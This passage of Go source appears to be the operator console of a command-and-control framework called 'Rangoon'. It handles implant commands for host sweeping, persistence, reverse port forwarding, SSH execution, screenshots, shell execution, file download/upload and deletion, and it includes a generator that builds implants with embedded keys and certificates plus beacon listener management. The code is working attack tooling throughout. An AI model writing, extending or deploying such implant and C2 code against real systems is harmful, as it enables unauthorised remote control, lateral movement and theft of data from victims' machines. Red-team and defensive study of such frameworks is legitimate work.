			fmt.Println("example build: GOOS=wasip1 GOARCH=wasm go build -o hello.wasm ./examples/wasm/hello")
			return "", nil, false
		}
		module, rerr := os.ReadFile(args[0])
		if rerr != nil {
			fmt.Println("wasm: local read failed:", rerr)
			return "", nil, false
		}
		if len(module) > maxConsoleWASMBytes {
			fmt.Printf("wasm: local file too large: %d bytes > %d bytes\n", len(module), maxConsoleWASMBytes)
			return "", nil, false
		}
		taskArgs := append([]string{base64.StdEncoding.EncodeToString(module)}, args[1:]...)
		return cmd, taskArgs, true
	case "hostsweep":
		if len(args) != 1 {
			fmt.Println("usage: hostsweep <base-prefix|cidr>   (e.g. 192.168.0 or 192.168.0.0/24)")
			return "", nil, false
		}
		return cmd, args, true
	case "persist":
		return cmd, args, true
	case "rportfwd":
		if len(args) == 2 && args[0] == "stop" {
			return "rportfwdstop", args[1:2], true
		}
		if len(args) != 3 {
			fmt.Println("usage: rportfwd <bind-port> <dest-host> <dest-port> | rportfwd stop <port>")
			return "", nil, false
		}
		return cmd, args, true
	case "link_tcp":
		if len(args) == 2 && args[0] == "stop" {
			return cmd, args, true
		}
		if len(args) != 1 && len(args) != 2 {
			fmt.Println("usage: link_tcp <port> | link_tcp <bind-host> <port> | link_tcp stop <port>")
			return "", nil, false
		}
		return cmd, args, true
	case "sshexec":
		if len(args) < 4 {
			fmt.Println("usage: sshexec <host[:port]> <user> <key-path> <command...>")
			return "", nil, false
		}
		return cmd, args, true
	case "screenshot":
		id, err := srv.Enqueue(sess.ID, "screenshot", nil)
		if err != nil {
			fmt.Println("enqueue failed:", err)
			return "", nil, false
		}
		local := filepath.Join("downloads", fmt.Sprintf("screenshot-%d.png", time.Now().Unix()))
		pendingOps[sess.ID+":"+id] = "download:" + local
		fmt.Printf("[%s] %s : running\n", sess.ID, id)
		return "", nil, false
	case "ls":
		path := "."
		if len(args) > 0 {
			path = args[0]
		}
		return cmd, []string{path}, true
	case "exec", "shell", "read", "rm":
		if len(args) == 0 {
			fmt.Printf("usage: %s <arg>\n", cmd)
			return "", nil, false
		}
		return cmd, args, true
	case "write":
		if len(args) < 2 {
			fmt.Println("usage: write <remote> <b64data>")
			return "", nil, false
		}
		return cmd, args, true
	case "sleep":
		if len(args) == 0 {
			fmt.Println("usage: sleep <sec> [jitter]")
			return "", nil, false
		}
		return cmd, args, true
	case "download":
		if len(args) < 1 {
			fmt.Println("usage: download <remote> [local]")
			return "", nil, false
		}
		local := filepath.Join("downloads", filepath.Base(args[0]))
		if len(args) > 1 {
			local = args[1]
		}
		id, err := srv.Enqueue(sess.ID, "read", []string{args[0]})
		if err != nil {
			fmt.Println("enqueue failed:", err)
			return "", nil, false
		}
		pendingOps[sess.ID+":"+id] = "download:" + local
		fmt.Printf("[%s] %s : running\n", sess.ID, id)
		return "", nil, false
	case "upload":
		if len(args) != 2 {
			fmt.Println("usage: upload <local> <remote>")
			return "", nil, false
		}
		data, err := os.ReadFile(args[0])
		if err != nil {
			fmt.Println("local read failed:", err)
			return "", nil, false
		}
		b64 := base64.StdEncoding.EncodeToString(data)
		return "write", []string{args[1], b64}, true
	case "kill":
		return "die", nil, true
	default:
		fmt.Printf("unknown command %q\n", cmd)
		return "", nil, false
	}
}

// doGenerate cross-compiles the implant with the server's PSK and config
// baked in - Rangoon's equivalent of "Attacks -> Packages".
func doGenerate(srv OperatorService, args []string, addr string) {
	opts := generator.Defaults(addr, srv.PSK())
	listenerName := ""

	for i := 0; i < len(args); i++ {
		parts := strings.SplitN(args[i], "=", 2)
		if len(parts) != 2 {
			fmt.Printf("bad generate flag %q (use --key=value)\n", args[i])
			return
		}
		val := parts[1]
		switch parts[0] {
		case "--listener":
			listenerName = val
		case "--type":
			opts.TransportType = val
		case "--os":
			opts.GOOS = val
		case "--arch":
			opts.GOARCH = val
		case "--sleep":
			opts.Sleep = val
		case "--jitter":
			opts.Jitter = val
		case "--url":
			opts.URL = val
		case "--out":
			opts.OutDir = val
		case "--name":
			opts.OutputName = val
		default:
			fmt.Printf("unknown generate flag %q\n", parts[0])
			return
		}
	}
	if listenerName != "" {
		listener, ok := findListener(srv.Listeners(), listenerName)
		if !ok {
			fmt.Printf("no such listener %q\n", listenerName)
			return
		}
		opts.ListenAddr = listener.BindAddr
		opts.URL = listener.PublicURL
		opts.TransportType = listener.Type
		if listener.Type == "https-mtls-beacon" {
			bundle, err := srv.AgentMTLSBundle()
			if err != nil {
				fmt.Println("mTLS bundle failed:", err)
				return
			}
			opts.ServerCertPEM = bundle.ServerCertPEM
			opts.ClientCertPEM = bundle.ClientCertPEM
			opts.ClientKeyPEM = bundle.ClientKeyPEM
		}
	}

	res, err := generator.Build(opts)
	if err != nil {
		fmt.Println(err)
		return
	}
	for _, warning := range res.Warnings {
		fmt.Println("warning:", warning)
	}
	fmt.Printf("built %s (os=%s arch=%s sleep=%s jitter=%s url=%s)\n", res.Path, res.GOOS, res.GOARCH, res.Sleep, res.Jitter, res.URL)
}

func printListeners(listeners []operatorapi.Listener) {
	if len(listeners) == 0 {
		fmt.Println("no listeners")
		return
	}
	fmt.Printf("%-14s %-17s %-10s %-18s %-30s %s\n", "NAME", "TYPE", "STATUS", "BIND", "URL", "ERROR")
	for _, listener := range listeners {
		fmt.Printf("%-14s %-17s %-10s %-18s %-30s %s\n",
			listener.Name, listener.Type, listener.Status, listener.BindAddr, listener.PublicURL, listener.Error)
	}
}

func handleListener(srv OperatorService, args []string) {
	if len(args) == 0 {
		fmt.Println("usage: listener add <name> [--type=https-beacon] --bind=ADDR --url=URL | listener stop <name>")
		return
	}
	switch args[0] {
	case "add":
		if len(args) < 2 {
			fmt.Println("usage: listener add <name> [--type=https-beacon] --bind=ADDR --url=URL")
			return
		}
		name := args[1]
		transportType := ""
		bindAddr := ""
		publicURL := ""
		for _, arg := range args[2:] {
			key, val, ok := strings.Cut(arg, "=")
			if !ok {
				fmt.Printf("bad listener flag %q (use --key=value)\n", arg)
				return
			}
			switch key {
			case "--type":
				transportType = val
			case "--bind":
				bindAddr = val
			case "--url":
				publicURL = val
			default:
				fmt.Printf("unknown listener flag %q\n", key)
				return
			}
		}
		if err := srv.AddListenerWithType(transportType, name, bindAddr, publicURL); err != nil {
			fmt.Println("listener add failed:", err)
			return
		}
		fmt.Printf("listener %s started\n", name)
	case "stop":
		if len(args) != 2 {
			fmt.Println("usage: listener stop <name>")
			return
		}
		if err := srv.StopListener(args[1]); err != nil {
			fmt.Println("listener stop failed:", err)
			return
		}
		fmt.Printf("listener %s stopped\n", args[1])
	default:
		fmt.Println("usage: listener add <name> [--type=https-beacon] --bind=ADDR --url=URL | listener stop <name>")
	}
}

func findListener(listeners []operatorapi.Listener, name string) (operatorapi.Listener, bool) {
	for _, listener := range listeners {
		if listener.Name == name {
			return listener, true
		}
	}
	return operatorapi.Listener{}, false
}

func emptyDash(s string) string {
	if s == "" {
		return "-"
	}
	return s
}
